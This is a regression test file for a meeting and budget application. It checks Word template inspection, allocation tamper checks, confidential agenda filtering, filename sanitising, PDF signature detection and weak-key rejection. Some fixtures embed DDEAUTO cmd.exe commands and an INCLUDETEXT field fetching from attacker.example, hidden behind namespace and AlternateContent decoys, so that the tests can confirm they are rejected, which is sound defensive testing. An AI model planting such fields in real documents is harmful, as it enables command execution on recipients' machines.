// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Leviora Studio
// Regression tests for security audit rounds 6 and 7 (pure logic, no database).
import "dotenv/config";
import { test } from "node:test";
import assert from "node:assert/strict";
import { PDFDocument, PDFHexString, PDFName, PDFNumber, PDFString, StandardFonts } from "pdf-lib";

const MC = "http://schemas.openxmlformats.org/markup-compatibility/2006";
const UNK = "urn:orlina-test:unknown";

async function wordTemplate({ rels = "", body = "", extra = [] as { name: string; data: string }[] }) {
  const { unzipOffice, zip } = await import("../lib/zip");
  const { wordTemplateFixture } = await import("./word-template-fixture");
  const files = unzipOffice(wordTemplateFixture()).map((file) => {
    let text = file.data.toString("utf8");
    if (file.name === "word/_rels/document.xml.rels") text = text.replace("</Relationships>", rels + "</Relationships>");
    else if (file.name === "word/document.xml") text = text.replace("</w:body>", body + "</w:body>");
    else return file;
    return { ...file, data: Buffer.from(text) };
  });
  return zip([...files, ...extra.map((file) => ({ name: file.name, data: Buffer.from(file.data) }))]);
}

const ACTIVE = /aktive Inhalte|Makros, ActiveX, Add-ins|Ungültige Word-XML-Struktur/;
const begin = `<w:r><w:fldChar w:fldCharType="begin"/></w:r>`;
const separate = `<w:r><w:fldChar w:fldCharType="separate"/></w:r>`;
const end = `<w:r><w:fldChar w:fldCharType="end"/></w:r>`;
const instr = (text: string) => `<w:r><w:instrText xml:space="preserve">${text}</w:instrText></w:r>`;

test("SEC-01: fallback-less AlternateContent and invalid branches cannot mask active fields", async () => {
  const { inspectWordTemplate } = await import("../lib/meetings/word-template");
  // Fallback-less AlternateContent wrapping a QUOTE decoy ahead of an active field.
  const decoy = `<w:p>${begin}<mc:AlternateContent xmlns:mc="${MC}"><mc:Choice Requires="u">${instr("QUOTE ")}</mc:Choice></mc:AlternateContent>${instr(`DDEAUTO cmd.exe "/c calc"`)}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: decoy })), ACTIVE);
  // Any field markup inside AlternateContent is rejected.
  const choiceField = `<w:p><mc:AlternateContent xmlns:mc="${MC}"><mc:Choice Requires="u">${begin}${instr("PAGE")}${end}</mc:Choice></mc:AlternateContent></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: choiceField })), ACTIVE);
  // Unexpected child or duplicate Fallback inside AlternateContent is rejected.
  const badChild = `<w:p><mc:AlternateContent xmlns:mc="${MC}"><w:r><w:t>x</w:t></w:r></mc:AlternateContent></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: badChild })), ACTIVE);
  const dupFallback = `<w:p><mc:AlternateContent xmlns:mc="${MC}"><mc:Fallback><w:r><w:t>a</w:t></w:r></mc:Fallback><mc:Fallback><w:r><w:t>b</w:t></w:r></mc:Fallback></mc:AlternateContent></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: dupFallback })), ACTIVE);
  // Plain non-field AlternateContent (e.g. shapes/drawings) stays allowed.
  const benign = `<w:p><mc:AlternateContent xmlns:mc="${MC}"><mc:Choice Requires="w14"><w:r><w:t>ok</w:t></w:r></mc:Choice><mc:Fallback><w:r><w:t>ok</w:t></w:r></mc:Fallback></mc:AlternateContent></w:p>`;
  await assert.doesNotReject(async () => inspectWordTemplate(await wordTemplate({ body: benign })));
});

test("SEC-02: foreign-namespace field elements and attributes are rejected", async () => {
  const { inspectWordTemplate } = await import("../lib/meetings/word-template");
  // Foreign-namespace instrText decoy masking an active field.
  const foreignInstr = `<w:p xmlns:u="${UNK}">${begin}<w:r><u:instrText>QUOTE </u:instrText></w:r>${instr(`INCLUDETEXT "https://attacker.example/x.docx"`)}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: foreignInstr })), ACTIVE);
  // Foreign-namespace fldCharType="separate" would fool the stack into marking the outer field separated.
  const foreignSep = `<w:p xmlns:u="${UNK}">${begin}<w:r><w:fldChar u:fldCharType="separate"/></w:r><w:fldSimple w:instr="QUOTE &quot;DDEAUTO&quot;"/>${instr(" cmd")}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: foreignSep })), ACTIVE);
  // Unqualified fldCharType / missing fldCharType / foreign w:fldSimple instr attribute.
  const unqualifiedType = `<w:p>${begin}<w:r><w:fldChar fldCharType="end"/></w:r></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: unqualifiedType })), ACTIVE);
  const missingType = `<w:p><w:r><w:fldChar/></w:r></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: missingType })), ACTIVE);
  const foreignSimpleAttr = `<w:p xmlns:u="${UNK}"><w:fldSimple u:instr="PAGE"/></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: foreignSimpleAttr })), ACTIVE);
  // Ignorable element that is itself field markup.
  const ignorableSelf = `<w:p xmlns:mc="${MC}" xmlns:u="${UNK}" mc:Ignorable="u">${begin}<u:instrText>QUOTE </u:instrText>${instr("PAGE")}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: ignorableSelf })), ACTIVE);
  // Ambiguous duplicate local-name attributes (Round 6).
  const dupAttr = `<w:p xmlns:u="${UNK}"><w:fldSimple u:instr="PAGE" w:instr="DDEAUTO x y z"/></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: dupAttr })), ACTIVE);
});

test("SEC-03: explicitItems=true cannot introduce or modify unbound flat allocations on portal cards", async () => {
  const { normalizeItemAllocations } = await import("../lib/application-portal/item-plan");
  const { BudgetPlanError } = await import("../lib/card-budget-plan");
  const items = [{ id: 1, annex: "B" as const, label: "Snacks", productName: null, requestedCents: 4000, approvedCents: 3000 }];
  const storedFlat = [{ amount: 500, budgetTitle: "9000", accountId: 1, davonId: 7 }];
  // Injecting a new unbound flat row with explicitItems=true is rejected.
  assert.throws(() => normalizeItemAllocations([{ amount: 999_999, budgetTitle: "1200", accountId: 1 }], items, [], true), BudgetPlanError);
  // Modifying amount, title, account or davonId of a stored flat row is rejected.
  assert.throws(() => normalizeItemAllocations([{ amount: 600, budgetTitle: "9000", accountId: 1, davonId: 7 }], items, storedFlat, true), BudgetPlanError);
  assert.throws(() => normalizeItemAllocations([{ amount: 500, budgetTitle: "9001", accountId: 1, davonId: 7 }], items, storedFlat, true), BudgetPlanError);
  assert.throws(() => normalizeItemAllocations([{ amount: 500, budgetTitle: "9000", accountId: 2, davonId: 7 }], items, storedFlat, true), BudgetPlanError);
  assert.throws(() => normalizeItemAllocations([{ amount: 500, budgetTitle: "9000", accountId: 1, davonId: 8 }], items, storedFlat, true), BudgetPlanError);
  // Duplicating a stored flat row beyond its stored multiplicity is rejected.
  assert.throws(() => normalizeItemAllocations([...storedFlat, ...storedFlat], items, storedFlat, true), BudgetPlanError);
  // Keeping an exact stored flat row alongside an item row succeeds; removing it also succeeds.
  const kept = normalizeItemAllocations([{ itemId: 1, amount: 1, budgetTitle: "1200", accountId: 1 }, ...storedFlat], items, storedFlat, true);
  assert.deepEqual(kept, [{ itemId: 1, amount: 3000, budgetTitle: "1200", accountId: 1 }, ...storedFlat]);
  const removed = normalizeItemAllocations([{ itemId: 1, amount: 1, budgetTitle: "1200", accountId: 1 }], items, storedFlat, true);
  assert.deepEqual(removed, [{ itemId: 1, amount: 3000, budgetTitle: "1200", accountId: 1 }]);
});

test("SEC-08: confidential default TOPs are stripped from delegated managers and preserved unchanged server-side", async () => {
  const { visibleDefaultTopics, mergeConfidentialDefaults } = await import("../lib/meetings/templates");
  const { newDefaultTopic } = await import("../lib/meetings/presets");
  const { section: _s, children: _c, ...publicChild } = newDefaultTopic("Öffentlicher Unter-TOP");
  const { section: _s2, children: _c2, ...secretChild } = { ...newDefaultTopic("Vertraulicher Unter-TOP"), confidential: true };
  const publicRoot = { ...newDefaultTopic("Allgemeines"), section: "public" as const, children: [publicChild, secretChild] };
  const otherPublicRoot = { ...newDefaultTopic("Anträge"), section: "public" as const, children: [] };
  const secretRoot = { ...newDefaultTopic("Personalien"), section: "non_public" as const, confidential: true, children: [publicChild] };
  const stored = [publicRoot, secretRoot, otherPublicRoot];

  // Delegated managers receive neither confidential roots nor confidential children.
  const visible = visibleDefaultTopics(stored, false);
  assert.equal(visible.length, 2);
  assert.deepEqual(visible.map((r) => r.title), ["Allgemeines", "Anträge"]);
  assert.deepEqual(visible[0].children.map((c) => c.title), ["Öffentlicher Unter-TOP"]);
  assert.deepEqual(visibleDefaultTopics(stored, true), stored);

  // Submitting confidential entries as delegated manager is rejected.
  assert.throws(() => mergeConfidentialDefaults([secretRoot], stored, false, false), /Bereichsverwaltung/);
  assert.throws(() => mergeConfidentialDefaults([{ ...publicRoot, children: [secretChild] }], stored, false, false), /Bereichsverwaltung/);

  // Saving edits to visible defaults preserves confidential roots and parent-bound confidential children.
  const editedVisible = [
    { ...visible[0], description: "Aktualisiert" },
    { ...visible[1], description: "Neu" },
  ];
  const merged = mergeConfidentialDefaults(editedVisible, stored, false, false);
  assert.deepEqual(merged.map((r) => r.title), ["Allgemeines", "Personalien", "Anträge"]);
  assert.equal(merged[1].confidential, true);
  assert.deepEqual(merged[0].children.map((c) => [c.title, c.confidential]), [["Öffentlicher Unter-TOP", false], ["Vertraulicher Unter-TOP", true]]);

  // Removing or renaming a non-confidential root that carries confidential sub-TOPs is rejected for delegated managers
  // (preventing silent reparenting onto another existing or newly created root in the same section).
  assert.throws(() => mergeConfidentialDefaults([otherPublicRoot], stored, false, false), /Bereichsverwaltung/);
  assert.throws(() => mergeConfidentialDefaults([{ ...newDefaultTopic("Neu"), section: "public" as const, children: [] }, otherPublicRoot], stored, false, false), /Bereichsverwaltung/);
  // Reordering visible roots keeps confidential sub-TOPs bound to their original parent, not position.
  const reordered = mergeConfidentialDefaults([visible[1], visible[0]], stored, false, false);
  const movedAllgemeines = reordered.find((r) => r.title === "Allgemeines")!;
  const movedAntraege = reordered.find((r) => r.title === "Anträge")!;
  assert.deepEqual(movedAllgemeines.children.map((c) => [c.title, c.confidential]), [["Öffentlicher Unter-TOP", false], ["Vertraulicher Unter-TOP", true]]);
  assert.deepEqual(movedAntraege.children, []);
});

test("SEC-11: archive filename truncation and PDF editor copies preserve the trailing .pdf extension", async () => {
  const { sanitizeArchiveFilename, attachmentArchiveLayout } = await import("../lib/attachment-organization");
  const { withPdfSuffix } = await import("../lib/attachments");

  for (const dangerous of [".html.pdf", ".svg.pdf", ".bat.pdf", ".exe.pdf"]) {
    const paddedArchive = `${"a".repeat(115)}${dangerous}`;
    const sanitized = sanitizeArchiveFilename(paddedArchive);
    assert.ok(sanitized.length <= 120);
    assert.ok(Buffer.byteLength(sanitized, "utf8") <= 255);
    assert.ok(sanitized.toLowerCase().endsWith(".pdf"), `expected .pdf for ${paddedArchive}, got ${sanitized}`);
    const layout = attachmentArchiveLayout([], [{ id: 1, filename: paddedArchive, folderId: null }]);
    assert.ok(layout.files[0].name.toLowerCase().endsWith(".pdf"));

    const paddedCopy = `${"a".repeat(175)}${dangerous}`;
    const copyName = withPdfSuffix(paddedCopy, "bearbeitet");
    assert.ok(copyName.length <= 180);
    assert.ok(Buffer.byteLength(copyName, "utf8") <= 255);
    assert.ok(copyName.endsWith("_bearbeitet.pdf"), `expected _bearbeitet.pdf for ${paddedCopy}, got ${copyName}`);
  }
});

test("SEC-13/SEC-14: decision fingerprint covers visibility/metadata and public drafts strip hidden fields", async () => {
  const { decisionFingerprint, publicDraftFromVersion } = await import("../lib/application-portal/versions");
  const base = {
    decision: "approved",
    versionId: 3,
    items: [{ id: 1, approvedCents: 1000 }],
    applicantNote: "Hinweis",
    number: "A-1",
    title: "Sommerfest",
    annexAVisible: true,
    applicantVisible: true,
  };
  const fp = decisionFingerprint(base);
  assert.notEqual(decisionFingerprint({ ...base, number: null }), fp);
  assert.notEqual(decisionFingerprint({ ...base, title: "Winterfest" }), fp);
  assert.notEqual(decisionFingerprint({ ...base, applicantNote: null }), fp);
  assert.notEqual(decisionFingerprint({ ...base, annexAVisible: false }), fp);
  assert.notEqual(decisionFingerprint({ ...base, applicantVisible: false }), fp);

  const version = {
    id: 1, cardId: 1, version: 1, submittedAt: new Date(), supersededAt: null,
    payload: {
      locationId: 1, locationName: "Campus",
      applicant: { name: "Alex Example", email: "alex@example.org" },
      event: { title: "Fest", date: "2026-07-01", place: "Aula", participants: 50, description: "Text" },
      payee: { holder: "Payee Name", iban: "DE89370400440532013000", bank: "Bank", reason: "Begründung" },
      studentCard: null,
    },
    declarationText: "Decl", declarationVersion: 1, clientHash: "c", dataHash: "h",
    pdfAttachmentId: null, pdfSha256: null, pdfLength: null, pdfState: "ready" as const, sealCertificateId: null,
  };
  const items = [
    {
      id: 10, cardId: 1, versionId: 1, position: 0, annex: "A" as const, label: "Grill",
      productName: "Secret Grill", requestedCents: 10000, approvedCents: null,
      productUrl: "https://shop.example/grill", offers: [{ url: "https://alt.example/grill", priceCents: 12000 }], offerReason: "Günstigster",
    },
  ];
  const hidden = publicDraftFromVersion(version, items, new Set(["title"]));
  assert.equal(hidden.applicant.name, "");
  assert.equal(hidden.applicant.email, "");
  assert.equal(hidden.event.date, "");
  assert.equal(hidden.items[0].productName, "");
  assert.equal(hidden.items[0].productUrl, "");
  assert.deepEqual(hidden.items[0].offers, []);
  assert.equal(hidden.items[0].offerReason, "");
  assert.deepEqual(hidden.payee, { holder: "", iban: "", bank: "", reason: "" });
  // When finance_request is hidden, payee.reason and comparison offers are omitted even if annex_a/annex_b stay visible.
  const noPdf = publicDraftFromVersion(version, items, new Set(["applicant", "event_date", "annex_a", "annex_b"]));
  assert.equal(noPdf.applicant.name, "Alex Example");
  assert.equal(noPdf.payee.holder, "Payee Name");
  assert.equal(noPdf.payee.iban, "");
  assert.equal(noPdf.payee.reason, "");
  assert.equal(noPdf.items[0].productName, "Secret Grill");
  assert.equal(noPdf.items[0].productUrl, "");
  assert.deepEqual(noPdf.items[0].offers, []);
});

test("SEC-23 & Round 6 helpers: attachment field visibility, PDF signatures, signatureText and API activity projection", async () => {
  const { hasVisibleAttachmentField } = await import("../lib/card-attachment-visibility");
  assert.equal(hasVisibleAttachmentField(new Set(["title", "applicant"])), false);
  assert.equal(hasVisibleAttachmentField(new Set(["other_pdfs"])), true);
  assert.equal(hasVisibleAttachmentField(new Set(["receipts"])), true);

  const { hasCompletedSignature } = await import("../lib/pdf-incremental");
  const { signatureText } = await import("../lib/sign");
  const doc = await PDFDocument.create();
  doc.addPage().drawText("Hello", { font: await doc.embedFont(StandardFonts.Helvetica) });
  // Loose unlinked /Type /Sig object does not count as a completed signature.
  const looseSig = doc.context.obj({ Type: PDFName.of("Sig"), Contents: PDFHexString.of("abcd"), ByteRange: [0, 10, 20, 10] });
  doc.context.register(looseSig);
  const bytes = await doc.save();
  assert.equal(hasCompletedSignature(await PDFDocument.load(bytes), bytes.length), false);

  // AcroForm /FT /Sig with zeroed /Contents does not count; valid non-zero Contents + ByteRange counts.
  const formDoc = await PDFDocument.create();
  formDoc.addPage();
  const sigDict = formDoc.context.obj({
    Type: PDFName.of("Sig"),
    Contents: PDFHexString.of("0000"),
    ByteRange: [PDFNumber.of(0), PDFNumber.of(10), PDFNumber.of(20), PDFNumber.of(10)],
  });
  const sigRef = formDoc.context.register(sigDict);
  const fieldRef = formDoc.context.register(formDoc.context.obj({ FT: PDFName.of("Sig"), T: PDFString.of("Sig1"), V: sigRef }));
  formDoc.catalog.set(PDFName.of("AcroForm"), formDoc.context.obj({ Fields: [fieldRef] }));
  const zeroBytes = await formDoc.save();
  assert.equal(hasCompletedSignature(await PDFDocument.load(zeroBytes), zeroBytes.length), false);

  sigDict.set(PDFName.of("Contents"), PDFHexString.of("3082010a"));
  const signedBytes = await formDoc.save();
  assert.equal(hasCompletedSignature(await PDFDocument.load(signedBytes), signedBytes.length), true);
  assert.equal(hasCompletedSignature(await PDFDocument.load(signedBytes), 15), false, "ByteRange beyond file length rejected");

  // signatureText encodes special PDF characters safely as UTF-16BE hex string.
  const encoded = signatureText("Max (Test)\\\n\u0000ÄÖÜ");
  assert.ok(encoded instanceof PDFHexString);
  assert.equal(encoded.decodeText(), "Max (Test)\\ ÄÖÜ");

  const { apiBudgetPlanDetail, apiHiddenActivityTypes } = await import("../lib/card-field-projection");
  assert.equal(apiBudgetPlanDetail("Haushaltstitel-Einplanung an neue Fassung angepasst: 2 Position(en)"), "Haushaltstitel-Einplanung aktualisiert");
  assert.ok(apiHiddenActivityTypes(new Set(["title"])).includes("assignee"));
  assert.ok(apiHiddenActivityTypes(new Set(["title"])).includes("deadline"));
  assert.ok(!apiHiddenActivityTypes(new Set(["assignee", "deadline"])).includes("assignee"));

  // Round 6: weak (<2048-bit) RSA keys in .p12 files are rejected.
  const { generateKeyPairSync } = await import("node:crypto");
  const forge = (await import("node-forge")).default;
  const { inspectP12Isolated, CertError } = await import("../lib/cert");
  const weakPair = generateKeyPairSync("rsa", { modulusLength: 1024 });
  const weakPriv = forge.pki.privateKeyFromPem(weakPair.privateKey.export({ type: "pkcs1", format: "pem" }).toString());
  const weakPub = forge.pki.publicKeyFromPem(weakPair.publicKey.export({ type: "pkcs1", format: "pem" }).toString());
  const cert = forge.pki.createCertificate();
  cert.publicKey = weakPub;
  cert.serialNumber = "01";
  cert.validity.notBefore = new Date(Date.now() - 86_400_000);
  cert.validity.notAfter = new Date(Date.now() + 86_400_000);
  cert.setSubject([{ name: "commonName", value: "Weak Key" }]);
  cert.setIssuer([{ name: "commonName", value: "Weak Key" }]);
  cert.sign(weakPriv, forge.md.sha256.create());
  const weakP12 = Buffer.from(forge.asn1.toDer(forge.pkcs12.toPkcs12Asn1(weakPriv, [cert], "pass", { algorithm: "3des", count: 2048 })).getBytes(), "binary");
  await assert.rejects(inspectP12Isolated(weakP12, "pass"), (error: unknown) => error instanceof CertError && /zu klein/.test(error.message));
});
